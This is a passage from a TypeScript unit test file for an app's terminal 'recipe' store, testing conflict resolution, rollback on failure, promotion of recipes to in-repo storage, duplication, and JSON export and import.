      it("'overwrite' resolution retries the IPC call with force:true and re-applies the edit", async () => {
        seedStore();
        const store = await importConflictStore();
        updateInRepoRecipeMock.mockRejectedValueOnce(makeConflictError("Conflict Recipe"));
        updateInRepoRecipeMock.mockResolvedValueOnce(undefined);

        const promise = useRecipeStore
          .getState()
          .updateRecipe("inrepo-test", { name: "Forced Name" });
        await Promise.resolve();
        await Promise.resolve();
        store.getState().resolveConflict("overwrite");
        await expect(promise).resolves.toBe("saved");

        expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(2);
        // Second call carries force:true and the previous-name (for rename support).
        const secondCall = updateInRepoRecipeMock.mock.calls[1];
        expect(secondCall?.[3]).toEqual({ force: true });
        expect(secondCall?.[2]).toBe("Conflict Recipe");

        // Optimistic edit landed back in state after the forced write.
        const state = useRecipeStore.getState();
        // After rename the recipe id is regenerated from the new name.
        expect(state.inRepoRecipes[0]?.name).toBe("Forced Name");
      });
    });

    describe("RECIPE_FORWARD_COMPAT_CONFLICT handling (#12261)", () => {
      // A refusal because the tracked file holds content this build can't
      // represent. Routed through the same conflict gate as the stale case —
      // the resolution (reload, or overwrite with force) is identical — but
      // tagged so the dialog can explain a different problem.
      function makeForwardCompatError(detail: string) {
        const err = new Error(
          `[AppError|RECIPE_FORWARD_COMPAT_CONFLICT|${encodeURIComponent(detail)}] ` +
            "Saving would delete unsupported content from 1 in-repo recipe file(s)"
        );
        err.name = "Error";
        return err;
      }

      async function importConflictStore() {
        const mod = await import("../recipeConflictStore");
        // Release rather than drop: clearing the field alone would leave an
        // earlier failed test's awaiter hanging forever.
        if (mod.useRecipeConflictStore.getState().pendingConflict) {
          mod.useRecipeConflictStore.getState().resolveConflict("cancel");
        }
        return mod.useRecipeConflictStore;
      }

      const inRepoRecipe = {
        id: "inrepo-fwd",
        name: "Future Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
      };

      function seedStore() {
        useRecipeStore.setState({
          inRepoRecipes: [inRepoRecipe],
          globalRecipes: [],
          projectRecipes: [],
          recipes: [inRepoRecipe],
          currentProjectId: "project-1",
        });
      }

      it("parks a forward-compat conflict carrying the main process's detail", async () => {
        seedStore();
        const store = await importConflictStore();
        const detail = 'future-recipe.json — terminal #2 (type "future-agent")';
        updateInRepoRecipeMock.mockRejectedValueOnce(makeForwardCompatError(detail));

        const promise = useRecipeStore.getState().updateRecipe("inrepo-fwd", { name: "Mine" });
        await Promise.resolve();
        await Promise.resolve();

        const pending = store.getState().pendingConflict;
        expect(pending?.reason).toBe("forward-compat");
        expect(pending?.detail).toBe(detail);

        store.getState().resolveConflict("cancel");
        await expect(promise).resolves.toBe("cancelled");
        // Rolled back — the rejected edit must not linger in memory.
        expect(useRecipeStore.getState().inRepoRecipes[0]?.name).toBe("Future Recipe");
      });

      it("'overwrite' retries with force:true, which is the guard's explicit resolution", async () => {
        seedStore();
        const store = await importConflictStore();
        updateInRepoRecipeMock.mockRejectedValueOnce(makeForwardCompatError("detail"));
        updateInRepoRecipeMock.mockResolvedValueOnce(undefined);

        const promise = useRecipeStore.getState().updateRecipe("inrepo-fwd", { name: "Mine" });
        await Promise.resolve();
        await Promise.resolve();
        store.getState().resolveConflict("overwrite");
        await expect(promise).resolves.toBe("saved");

        expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(2);
        expect(updateInRepoRecipeMock.mock.calls[1]?.[3]).toEqual({ force: true });
      });

      it("leaves unrelated AppErrors to propagate rather than opening the dialog", async () => {
        seedStore();
        const store = await importConflictStore();
        const err = new Error("[AppError|VALIDATION|nope] Invalid recipe");
        err.name = "Error";
        updateInRepoRecipeMock.mockRejectedValueOnce(err);

        await expect(
          useRecipeStore.getState().updateRecipe("inrepo-fwd", { name: "Mine" })
        ).rejects.toThrow();
        expect(store.getState().pendingConflict).toBeNull();
      });
    });

    it("updateRecipe rolls back inRepoRecipes on failure", async () => {
      const inRepoRecipe = {
        id: "inrepo-test",
        name: "Team Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
      };
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        globalRecipes: [],
        projectRecipes: [],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });

      updateInRepoRecipeMock.mockRejectedValueOnce(new Error("write error"));

      await expect(
        useRecipeStore.getState().updateRecipe("inrepo-test", { name: "New Name" })
      ).rejects.toThrow("write error");

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes[0]?.name).toBe("Team Recipe");
      expect(state.recipes[0]?.name).toBe("Team Recipe");
    });

    it("createRecipe with projectId generates an opaque id (not name-derived) with inrepo scope", async () => {
      await useRecipeStore
        .getState()
        .createRecipe(
          "project-1",
          "My Dev Setup",
          undefined,
          [{ type: "terminal", title: "Shell", env: {} }],
          false
        );

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(1);
      // Id is opaque — independent of the (mutable) name — so a rename can't
      // orphan it (#9195).
      expect(state.inRepoRecipes[0]?.id).toMatch(/^recipe-/);
      expect(state.inRepoRecipes[0]?.id).not.toContain("my-dev-setup");
      expect(state.inRepoRecipes[0]?.scope).toBe("inrepo");
      expect(updateInRepoRecipeMock).toHaveBeenCalledWith(
        "project-1",
        expect.objectContaining({
          name: "My Dev Setup",
          scope: "inrepo",
        })
      );
    });

    it("updateRecipe with name change deletes old in-repo file", async () => {
      useRecipeStore.setState({
        inRepoRecipes: [
          {
            id: "inrepo-old-name",
            name: "Old Name",
            terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
            createdAt: 500,
          },
        ],
        projectRecipes: [],
        globalRecipes: [],
        recipes: [
          {
            id: "inrepo-old-name",
            name: "Old Name",
            terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
            createdAt: 500,
          },
        ],
        currentProjectId: "project-1",
      });

      await expect(
        useRecipeStore.getState().updateRecipe("inrepo-old-name", { name: "New Name" })
      ).resolves.toBe("saved");

      expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
      // The id is stable across the rename; previousName tells the main process
      // which old-name file to delete.
      expect(updateInRepoRecipeMock).toHaveBeenCalledWith(
        "project-1",
        expect.objectContaining({ id: "inrepo-old-name", name: "New Name" }),
        "Old Name"
      );
      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes[0]?.id).toBe("inrepo-old-name");
    });

    it("importRecipe with projectId routes to in-repo storage", async () => {
      const input = JSON.stringify({
        name: "Imported Project",
        terminals: [{ type: "terminal", command: "npm test" }],
      });

      await useRecipeStore.getState().importRecipe("project-1", input);

      expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
      expect(addRecipeMock).not.toHaveBeenCalled();

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(1);
      expect(state.inRepoRecipes[0]?.id).toMatch(/^recipe-/);
      expect(state.inRepoRecipes[0]?.scope).toBe("inrepo");
    });

    it("rename to same normalized name does not delete the file", async () => {
      useRecipeStore.setState({
        inRepoRecipes: [
          {
            id: "inrepo-cafe",
            name: "Cafe",
            terminals: [{ type: "terminal" as const }],
            createdAt: 500,
          },
        ],
        projectRecipes: [],
        globalRecipes: [],
        recipes: [
          {
            id: "inrepo-cafe",
            name: "Cafe",
            terminals: [{ type: "terminal" as const }],
            createdAt: 500,
          },
        ],
        currentProjectId: "project-1",
      });

      await useRecipeStore.getState().updateRecipe("inrepo-cafe", { name: "cafe" });

      expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
      expect(deleteInRepoRecipeMock).not.toHaveBeenCalled();
      expect(useRecipeStore.getState().inRepoRecipes[0]?.name).toBe("cafe");
    });
  });

  describe("saveToRepo", () => {
    const globalRecipe = {
      id: "global-1",
      name: "My Global Recipe",
      terminals: [{ type: "terminal" as const, title: "Shell", command: "npm test", env: {} }],
      createdAt: 1000,
    };

    const projectRecipe = {
      id: "project-recipe-1",
      name: "My Project Recipe",
      projectId: "project-1",
      worktreeId: "wt-1",
      terminals: [{ type: "terminal" as const, title: "Shell", command: "npm start", env: {} }],
      createdAt: 2000,
    };

    function setupWithGlobal() {
      useRecipeStore.setState({
        globalRecipes: [globalRecipe],
        projectRecipes: [],
        inRepoRecipes: [],
        recipes: [globalRecipe],
        currentProjectId: "project-1",
      });
    }

    function setupWithProject() {
      useRecipeStore.setState({
        globalRecipes: [],
        projectRecipes: [projectRecipe],
        inRepoRecipes: [],
        recipes: [projectRecipe],
        currentProjectId: "project-1",
      });
    }

    it("promotes a global recipe to in-repo, keeping original", async () => {
      setupWithGlobal();
      await useRecipeStore.getState().saveToRepo("global-1", false);

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(1);
      expect(state.inRepoRecipes[0]?.id).toMatch(/^recipe-/);
      expect(state.inRepoRecipes[0]?.scope).toBe("inrepo");
      expect(state.inRepoRecipes[0]?.name).toBe("My Global Recipe");
      expect(state.inRepoRecipes[0]).not.toHaveProperty("projectId");
      expect(state.inRepoRecipes[0]).not.toHaveProperty("worktreeId");
      expect(state.globalRecipes).toHaveLength(1);
      expect(updateInRepoRecipeMock).toHaveBeenCalledWith(
        "project-1",
        expect.objectContaining({ name: "My Global Recipe", scope: "inrepo" })
      );
      expect(globalDeleteRecipeMock).not.toHaveBeenCalled();
    });

    it("promotes a global recipe and deletes original", async () => {
      setupWithGlobal();
      await useRecipeStore.getState().saveToRepo("global-1", true);

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(1);
      expect(state.globalRecipes).toHaveLength(0);
      expect(globalDeleteRecipeMock).toHaveBeenCalledWith("global-1");
    });

    it("promotes a project-local recipe, keeping original (shadowed by name)", async () => {
      setupWithProject();
      await useRecipeStore.getState().saveToRepo("project-recipe-1", false);

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(1);
      expect(state.projectRecipes).toHaveLength(1);
      // Both recipes appear: project is marked shadowed, in-repo is the winner
      const matching = state.recipes.filter((r) => r.name === "My Project Recipe");
      expect(matching).toHaveLength(2);
      const project = matching.find((r) => r.id === "project-recipe-1");
      const inRepo = matching.find((r) => r.scope === "inrepo");
      expect(project?.shadowedBy).toBe("My Project Recipe");
      expect(inRepo?.shadowedBy).toBeUndefined();
    });

    it("promotes a project-local recipe and deletes original", async () => {
      setupWithProject();
      await useRecipeStore.getState().saveToRepo("project-recipe-1", true);

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(1);
      expect(state.projectRecipes).toHaveLength(0);
      expect(deleteRecipeMock).toHaveBeenCalledWith("project-1", "project-recipe-1");
    });

    it("strips projectId and worktreeId from promoted recipe", async () => {
      setupWithProject();
      await useRecipeStore.getState().saveToRepo("project-recipe-1", false);

      const promoted = updateInRepoRecipeMock.mock.calls[0]?.[1];
      expect(promoted.projectId).toBeUndefined();
      expect(promoted.worktreeId).toBeUndefined();
    });

    it("rolls back all slices when updateInRepoRecipe fails", async () => {
      setupWithGlobal();
      updateInRepoRecipeMock.mockRejectedValueOnce(new Error("disk error"));

      await expect(useRecipeStore.getState().saveToRepo("global-1", true)).rejects.toThrow(
        "disk error"
      );

      const state = useRecipeStore.getState();
      expect(state.globalRecipes).toHaveLength(1);
      expect(state.inRepoRecipes).toHaveLength(0);
      expect(state.recipes).toHaveLength(1);
    });

    it("keeps in-repo copy when delete-original fails after successful write", async () => {
      setupWithGlobal();
      globalDeleteRecipeMock.mockRejectedValueOnce(new Error("delete failed"));

      await expect(useRecipeStore.getState().saveToRepo("global-1", true)).rejects.toThrow(
        "delete failed"
      );

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(1);
      expect(state.globalRecipes).toHaveLength(1);
      expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
    });

    it("deleteRecipe finds shadowed project recipe after saveToRepo", async () => {
      setupWithProject();
      await useRecipeStore.getState().saveToRepo("project-recipe-1", false);

      // The project recipe is shadowed in the merged list, but deleteRecipe should still find it
      await useRecipeStore.getState().deleteRecipe("project-recipe-1");

      const state = useRecipeStore.getState();
      expect(state.projectRecipes).toHaveLength(0);
      expect(state.inRepoRecipes).toHaveLength(1);
      expect(deleteRecipeMock).toHaveBeenCalledWith("project-1", "project-recipe-1");
    });

    it("throws when recipe is not found", async () => {
      useRecipeStore.setState({ recipes: [], currentProjectId: "project-1" });
      await expect(useRecipeStore.getState().saveToRepo("nonexistent")).rejects.toThrow(
        "not found"
      );
    });

    it("throws when recipe is already in-repo", async () => {
      const inRepoRecipe = {
        id: "inrepo-test",
        name: "Test",
        terminals: [{ type: "terminal" as const }],
        createdAt: 500,
      };
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });
      await expect(useRecipeStore.getState().saveToRepo("inrepo-test")).rejects.toThrow(
        "already in-repo"
      );
    });

    it("throws when no current project", async () => {
      useRecipeStore.setState({
        globalRecipes: [globalRecipe],
        recipes: [globalRecipe],
        currentProjectId: null,
      });
      await expect(useRecipeStore.getState().saveToRepo("global-1")).rejects.toThrow(
        "No current project"
      );
    });

    it("upserts without duplicating when called twice for the same recipe", async () => {
      setupWithGlobal();
      await useRecipeStore.getState().saveToRepo("global-1", false);
      await useRecipeStore.getState().saveToRepo("global-1", false);

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(1);
    });

    describe("overwriting a team recipe that has a ProjectFileStore mirror", () => {
      const existingInRepo = {
        id: "recipe-existing-abc",
        name: "My Recipe",
        scope: "inrepo" as const,
        terminals: [{ type: "terminal" as const, command: "old", env: {} }],
        createdAt: 100,
      };
      const mirror = {
        ...existingInRepo,
        projectId: "project-1",
        worktreeId: "wt-1",
        lastUsedAt: 50,
        usageHistory: [40, 50],
      };
      // Slugs to the same my-recipe.json as "My Recipe".
      const globalSource = {
        id: "global-variant",
        name: "my recipe",
        terminals: [{ type: "terminal" as const, command: "new", env: {} }],
        createdAt: 200,
      };
      const localSource = {
        ...globalSource,
        id: "project-variant",
        projectId: "project-1",
      };
      const setup = (source: TerminalRecipe) => {
        const global = source.projectId === undefined ? [source] : [];
        const project = source.projectId === undefined ? [mirror] : [mirror, source];
        useRecipeStore.setState({
          globalRecipes: global,
          projectRecipes: project,
          inRepoRecipes: [existingInRepo],
          recipes: mergeRecipes(global, project, [existingInRepo], []),
          currentProjectId: "project-1",
        });
      };
      const commandOf = (list: TerminalRecipe[], id: string) =>
        list.find((r) => r.id === id)?.terminals[0]?.command;

      it("replaces the mirror, so the row and the launch list show the new content", async () => {
        setup(globalSource);

        await useRecipeStore.getState().saveToRepo("global-variant", false);

        const state = useRecipeStore.getState();
        expect(state.recipes.filter((r) => r.id === existingInRepo.id)).toHaveLength(1);
        expect(commandOf(state.recipes, existingInRepo.id)).toBe("new");
        expect(state.projectRecipes).toHaveLength(1);
        expect(state.projectRecipes[0]).toMatchObject({
          id: existingInRepo.id,
          projectId: "project-1",
          worktreeId: "wt-1",
          lastUsedAt: 50,
          usageHistory: [40, 50],
        });
        expect(commandOf(state.projectRecipes, existingInRepo.id)).toBe("new");
      });

      it("puts the old mirror back with the rest when persisting fails", async () => {
        setup(globalSource);
        updateInRepoRecipeMock.mockRejectedValueOnce(new Error("disk full"));

        await expect(useRecipeStore.getState().saveToRepo("global-variant", false)).rejects.toThrow(
          "disk full"
        );

        const state = useRecipeStore.getState();
        expect(commandOf(state.projectRecipes, existingInRepo.id)).toBe("old");
        expect(commandOf(state.inRepoRecipes, existingInRepo.id)).toBe("old");
      });

      it("keeps the new mirror, and the original, when deleting the original fails", async () => {
        setup(localSource);
        deleteRecipeMock.mockRejectedValueOnce(new Error("locked"));

        await expect(useRecipeStore.getState().saveToRepo("project-variant", true)).rejects.toThrow(
          "locked"
        );

        const state = useRecipeStore.getState();
        expect(state.projectRecipes.map((r) => r.id).sort()).toEqual(
          [existingInRepo.id, "project-variant"].sort()
        );
        expect(commandOf(state.projectRecipes, existingInRepo.id)).toBe("new");
        expect(commandOf(state.inRepoRecipes, existingInRepo.id)).toBe("new");
      });
    });

    it("reuses an existing in-repo id when promoting a filename-slug variant of an existing name", async () => {
      const existingInRepo = {
        id: "recipe-existing-abc",
        name: "My Recipe",
        scope: "inrepo" as const,
        terminals: [{ type: "terminal" as const, env: {} }],
        createdAt: 100,
      };
      const localVariant = {
        id: "project-variant",
        name: "my recipe", // slugs to the same my-recipe.json as "My Recipe"
        projectId: "project-1",
        terminals: [{ type: "terminal" as const, env: {} }],
        createdAt: 200,
      };
      useRecipeStore.setState({
        globalRecipes: [],
        projectRecipes: [localVariant],
        inRepoRecipes: [existingInRepo],
        recipes: [localVariant, existingInRepo],
        currentProjectId: "project-1",
      });

      await expect(
        useRecipeStore.getState().saveToRepo("project-variant", false)
      ).resolves.toBeUndefined();

      // Reuses the existing in-repo id (same on-disk filename) — an idempotent
      // update, not a duplicate that would hit an on-disk stale conflict.
      const promoted = updateInRepoRecipeMock.mock.calls[0]?.[1];
      expect(promoted.id).toBe("recipe-existing-abc");
      expect(useRecipeStore.getState().inRepoRecipes).toHaveLength(1);
    });
  });

  describe("duplicateRecipe (#17200)", () => {
    // The project the view shows, which the recipe store's own id has to agree with.
    let liveProjectId: string | null = null;
    beforeEach(() => {
      liveProjectId = "proj-1";
      setCurrentProjectIdAccessor(() => liveProjectId);
    });
    afterEach(() => {
      setCurrentProjectIdAccessor(() => null);
    });

    const seed = (opts: {
      global?: TerminalRecipe[];
      project?: TerminalRecipe[];
      inRepo?: TerminalRecipe[];
      plugin?: TerminalRecipe[];
      currentProjectId?: string | null;
    }) => {
      const global = opts.global ?? [];
      const project = opts.project ?? [];
      const inRepo = opts.inRepo ?? [];
      const plugin = opts.plugin ?? [];
      useRecipeStore.setState({
        globalRecipes: global,
        projectRecipes: project,
        inRepoRecipes: inRepo,
        pluginRecipes: plugin,
        recipes: mergeRecipes(global, project, inRepo, plugin),
        currentProjectId: opts.currentProjectId === undefined ? "proj-1" : opts.currentProjectId,
      });
    };
    const team = (extra: Partial<TerminalRecipe> = {}): TerminalRecipe => ({
      id: "inrepo-team",
      name: "Team recipe",
      scope: "inrepo",
      terminals: [{ type: "terminal", command: "team-only" }],
      createdAt: 200,
      autoAssign: "prompt",
      ...extra,
    });

    it("copies a team recipe into the open project's repo, never into Global", async () => {
      seed({ inRepo: [team()] });

      await useRecipeStore.getState().duplicateRecipe("inrepo-team");

      expect(globalAddRecipeMock).not.toHaveBeenCalled();
      expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
      const [projectId, copy] = updateInRepoRecipeMock.mock.calls[0]!;
      expect(projectId).toBe("proj-1");
      expect(copy).toMatchObject({
        name: "Team recipe (Copy)",
        projectId: "proj-1",
        scope: "inrepo",
        autoAssign: "prompt",
        showInEmptyState: false,
        terminals: [{ type: "terminal", command: "team-only" }],
      });
      expect(copy.id).not.toBe("inrepo-team");
      expect(useRecipeStore.getState().globalRecipes).toEqual([]);
      expect(useRecipeStore.getState().inRepoRecipes.map((r) => r.name)).toEqual([
        "Team recipe",
        "Team recipe (Copy)",
      ]);
    });

    it("recognises a team recipe by its scope when its id is opaque", async () => {
      seed({ inRepo: [team({ id: "recipe-opaque-id" })] });

      await useRecipeStore.getState().duplicateRecipe("recipe-opaque-id");

      expect(globalAddRecipeMock).not.toHaveBeenCalled();
      expect(updateInRepoRecipeMock.mock.calls[0]![0]).toBe("proj-1");
    });

    it("refuses a team recipe's copy once the view has dropped to no project, and writes nothing", async () => {
      seed({ inRepo: [team()] });
      liveProjectId = null;

      await expect(useRecipeStore.getState().duplicateRecipe("inrepo-team")).rejects.toThrow(
        "Open a project"
      );

      expect(globalAddRecipeMock).not.toHaveBeenCalled();
      expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
    });

    it("copies the env values the team row's local mirror carries", async () => {
      const mirror = team({
        projectId: "proj-1",
        terminals: [{ type: "terminal", command: "dev", env: { TOKEN: "local-secret" } }],
      });
      seed({
        inRepo: [team({ terminals: [{ type: "terminal", command: "dev" }] })],
        project: [mirror],
      });

      await useRecipeStore.getState().duplicateRecipe("inrepo-team");

      const copy = updateInRepoRecipeMock.mock.calls[0]![1];
      expect(copy.terminals[0].env).toEqual({ TOKEN: "local-secret" });
    });

    it("refuses a team recipe's copy when no project is open, and writes nothing", async () => {
      seed({ inRepo: [team()], currentProjectId: null });

      await expect(useRecipeStore.getState().duplicateRecipe("inrepo-team")).rejects.toThrow(
        "Open a project"
      );

      expect(globalAddRecipeMock).not.toHaveBeenCalled();
      expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
      expect(useRecipeStore.getState().globalRecipes).toEqual([]);
      expect(useRecipeStore.getState().inRepoRecipes).toHaveLength(1);
    });

    it("copies the local row a team recipe overrides, not the team recipe", async () => {
      const local: TerminalRecipe = {
        id: "recipe-local-1",
        name: "Shared Recipe",
        projectId: "proj-1",
        terminals: [{ type: "terminal", command: "local-only" }],
        createdAt: 100,
      };
      seed({
        project: [local],
        inRepo: [
          team({
            id: "inrepo-shared-recipe",
            name: "Shared Recipe",
            terminals: [{ type: "terminal", command: "team-only" }],
          }),
        ],
      });
      expect(
        useRecipeStore.getState().recipes.find((r) => r.id === "recipe-local-1")?.shadowedBy
      ).toBe("Shared Recipe");

      await useRecipeStore.getState().duplicateRecipe("recipe-local-1");

      const copy = updateInRepoRecipeMock.mock.calls[0]![1];
      expect(copy.name).toBe("Shared Recipe (Copy)");
      expect(copy.terminals[0].command).toBe("local-only");
    });

    it("keeps a global recipe's copy global", async () => {
      seed({ global: [{ ...team(), id: "g-1", scope: undefined, name: "Global recipe" }] });

      await useRecipeStore.getState().duplicateRecipe("g-1");

      expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
      expect(globalAddRecipeMock).toHaveBeenCalledTimes(1);
      expect(globalAddRecipeMock.mock.calls[0]![0]).toMatchObject({
        name: "Global recipe (Copy)",
        projectId: undefined,
      });
    });

    it("names a repeated copy past the ones already there", async () => {
      seed({ inRepo: [team(), team({ id: "inrepo-copy", name: "Team recipe (Copy)" })] });

      await useRecipeStore.getState().duplicateRecipe("inrepo-team");

      expect(updateInRepoRecipeMock.mock.calls[0]![1].name).toBe("Team recipe (Copy 2)");
    });

    it("rejects a recipe that is not in the list", async () => {
      seed({});

      await expect(useRecipeStore.getState().duplicateRecipe("nope")).rejects.toThrow(
        "Recipe nope not found"
      );
      expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
      expect(globalAddRecipeMock).not.toHaveBeenCalled();
    });

    it("rolls the copy back and rejects when it can't be saved", async () => {
      seed({ inRepo: [team()] });
      updateInRepoRecipeMock.mockRejectedValueOnce(new Error("EACCES"));

      await expect(useRecipeStore.getState().duplicateRecipe("inrepo-team")).rejects.toThrow(
        "EACCES"
      );

      expect(useRecipeStore.getState().inRepoRecipes.map((r) => r.name)).toEqual(["Team recipe"]);
    });
  });

  describe("file export/import", () => {
    it("exportRecipeToFile calls client with recipe name and JSON", async () => {
      useRecipeStore.setState({
        recipes: [
          {
            id: "r-1",
            name: "My Recipe",
            projectId: "proj-1",
            terminals: [{ type: "terminal" as const }],
            createdAt: 100,
          },
        ],
        projectRecipes: [
          {
            id: "r-1",
            name: "My Recipe",
            projectId: "proj-1",
            terminals: [{ type: "terminal" as const }],
            createdAt: 100,
          },
        ],
        globalRecipes: [],
      });

      await useRecipeStore.getState().exportRecipeToFile("r-1");

      expect(exportRecipeToFileMock).toHaveBeenCalledWith("My Recipe", expect.any(String));
      const json = JSON.parse(exportRecipeToFileMock.mock.calls[0]![1]);
      expect(json).not.toHaveProperty("projectId");
    });

    describe("a local recipe overridden by a team recipe (#17200)", () => {
      const loadShadowedPair = async () => {
        const localRecipe = {
          id: "recipe-local-1",
          name: "Shared Recipe",
          projectId: "proj-1",
          terminals: [{ type: "terminal" as const, command: "local-only" }],
          createdAt: 100,
        };
        const teamRecipe = {
          id: "inrepo-shared-recipe",
          name: "Shared Recipe",
          scope: "inrepo" as const,
          terminals: [{ type: "terminal" as const, command: "team-only" }],
          createdAt: 200,
        };
        globalGetRecipesMock.mockResolvedValueOnce([]);
        getRecipesMock.mockResolvedValueOnce({ recipes: [localRecipe], collisions: [] });
        getInRepoRecipesMock.mockResolvedValueOnce([teamRecipe]);
        await useRecipeStore.getState().loadRecipes("proj-1");
        expect(
          useRecipeStore.getState().recipes.find((r) => r.id === localRecipe.id)?.shadowedBy
        ).toBe("Shared Recipe");
        return { localRecipe, teamRecipe };
      };

      it("exportRecipe copies the local row the user chose, not the team recipe", async () => {
        const { localRecipe, teamRecipe } = await loadShadowedPair();

        const local = JSON.parse(useRecipeStore.getState().exportRecipe(localRecipe.id)!);
        expect(local.id).toBe(localRecipe.id);
        expect(local.terminals[0].command).toBe("local-only");
        expect(local).not.toHaveProperty("shadowedBy");
        expect(local).not.toHaveProperty("projectId");

        const team = JSON.parse(useRecipeStore.getState().exportRecipe(teamRecipe.id)!);
        expect(team.id).toBe(teamRecipe.id);
        expect(team.terminals[0].command).toBe("team-only");
      });

      it("exportRecipeToFile writes the local row the user chose, not the team recipe", async () => {
        const { localRecipe } = await loadShadowedPair();

        await useRecipeStore.getState().exportRecipeToFile(localRecipe.id);

        expect(exportRecipeToFileMock).toHaveBeenCalledTimes(1);
        const written = JSON.parse(exportRecipeToFileMock.mock.calls[0]![1]);
        expect(written.id).toBe(localRecipe.id);
        expect(written.terminals[0].command).toBe("local-only");
      });

      it("still runs the team recipe a shadowed row defers to", async () => {
        const { localRecipe, teamRecipe } = await loadShadowedPair();

        expect(useRecipeStore.getState().getRecipeById(localRecipe.id)?.id).toBe(teamRecipe.id);
      });
    });

    it("exportRecipeToFile reports a cancelled picker as false, and a vanished row as an error", async () => {
      const recipe = {
        id: "r-3",
        name: "Cancelled",
        projectId: "proj-1",
        terminals: [{ type: "terminal" as const }],
        createdAt: 100,
      };
      useRecipeStore.setState({ recipes: [recipe], projectRecipes: [recipe], globalRecipes: [] });
      exportRecipeToFileMock.mockResolvedValueOnce(false);

      await expect(useRecipeStore.getState().exportRecipeToFile("r-3")).resolves.toBe(false);
      await expect(useRecipeStore.getState().exportRecipeToFile("gone")).rejects.toThrow(
        "Recipe gone not found"
      );
      expect(exportRecipeToFileMock).toHaveBeenCalledTimes(1);
    });

    it("round-trips an agent step's When done through export and import (#16172)", async () => {
      const recipe = {
        id: "r-2",
        name: "Reviewer",
        projectId: "proj-1",
        terminals: [
          { type: "claude" as const, initialPrompt: "Review", whenDone: "close" as const },
          { type: "terminal" as const, command: "ls" },
        ],
        createdAt: 100,
      };
      useRecipeStore.setState({ recipes: [recipe], projectRecipes: [recipe], globalRecipes: [] });

      const json = useRecipeStore.getState().exportRecipe("r-2")!;
      await useRecipeStore.getState().importRecipe("proj-1", json);

      const imported = updateInRepoRecipeMock.mock.calls.at(-1)?.[1] as TerminalRecipe;
      expect(imported.terminals[0]?.whenDone).toBe("close");
      expect("whenDone" in imported.terminals[1]!).toBe(false);
    });

    it("readRecipeFile reports a cancelled pick", async () => {
      importRecipeFromFileMock.mockResolvedValueOnce(null);
      const result = await useRecipeStore.getState().readRecipeFile();
      expect(result).toEqual({ status: "cancelled" });
    });

    // Where a file goes is the user's choice, so reading one saves nothing (#16658).
    it("readRecipeFile shows a clean file as it would be saved, and saves nothing", async () => {
      const before = useRecipeStore.getState().recipes;
      importRecipeFromFileMock.mockResolvedValueOnce({
        fileName: "from-file.json",
        json: JSON.stringify({
          name: "From file",
          terminals: [
            { type: "terminal", command: " ls " },
            { type: "claude", title: "Lead" },
          ],
        }),
      });

      const result = await useRecipeStore.getState().readRecipeFile();

      expect(result.status).toBe("ready");
      if (result.status !== "ready") return;
      expect(result.fileName).toBe("from-file.json");
      expect(result.recipe.name).toBe("From file");
      // The sanitized terminals the save would write, not the file's raw ones.
      expect(result.recipe.terminals.map((t) => [t.type, t.command, t.title])).toEqual([
        ["terminal", "ls", undefined],
        ["claude", undefined, "Lead"],
      ]);
      expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
      expect(globalAddRecipeMock).not.toHaveBeenCalled();
      expect(useRecipeStore.getState().recipes).toBe(before);
    });

    it("readRecipeFile hands back a file that would lose terminals, unsaved (#15044)", async () => {
      const json = JSON.stringify({
        name: "From file",
        terminals: [{ type: "terminal", command: "ls" }, { type: "acme-agent" }],
      });
      importRecipeFromFileMock.mockResolvedValueOnce({ fileName: "from-file.json", json });

      const result = await useRecipeStore.getState().readRecipeFile();

      expect(result.status).toBe("refused");
      if (result.status !== "refused") return;
      expect(result.json).toBe(json);
      expect(result.error).toBeInstanceOf(RecipeImportDropsTerminalsError);
      expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
    });

    it("readRecipeFile refuses an empty file instead of treating it as a cancelled pick", async () => {
      importRecipeFromFileMock.mockResolvedValueOnce({ fileName: "empty.json", json: "  \n" });

      const result = await useRecipeStore.getState().readRecipeFile();

      expect(result.status).toBe("refused");
      if (result.status !== "refused") return;
      expect(result.fileName).toBe("empty.json");
      expect(result.error).toBeInstanceOf(RecipeImportInvalidError);
    });

    it("readRecipeFile refuses JSON that isn't a recipe as content to fix", async () => {
      importRecipeFromFileMock.mockResolvedValueOnce({
        fileName: "settings.json",
        json: JSON.stringify({ theme: "bondi" }),
      });

      const result = await useRecipeStore.getState().readRecipeFile();

      expect(result.status).toBe("refused");
      if (result.status !== "refused") return;
      expect(result.error).toBeInstanceOf(RecipeImportInvalidError);
      expect((result.error as RecipeImportInvalidError).title).toBe("This JSON isn't a recipe");
    });

    it("importRecipe resolves to the recipe it saved", async () => {
      const saved = await useRecipeStore
        .getState()
        .importRecipe(
          undefined,
          JSON.stringify({ name: "Saved", terminals: [{ type: "terminal" }] })
        );
      expect(saved.name).toBe("Saved");
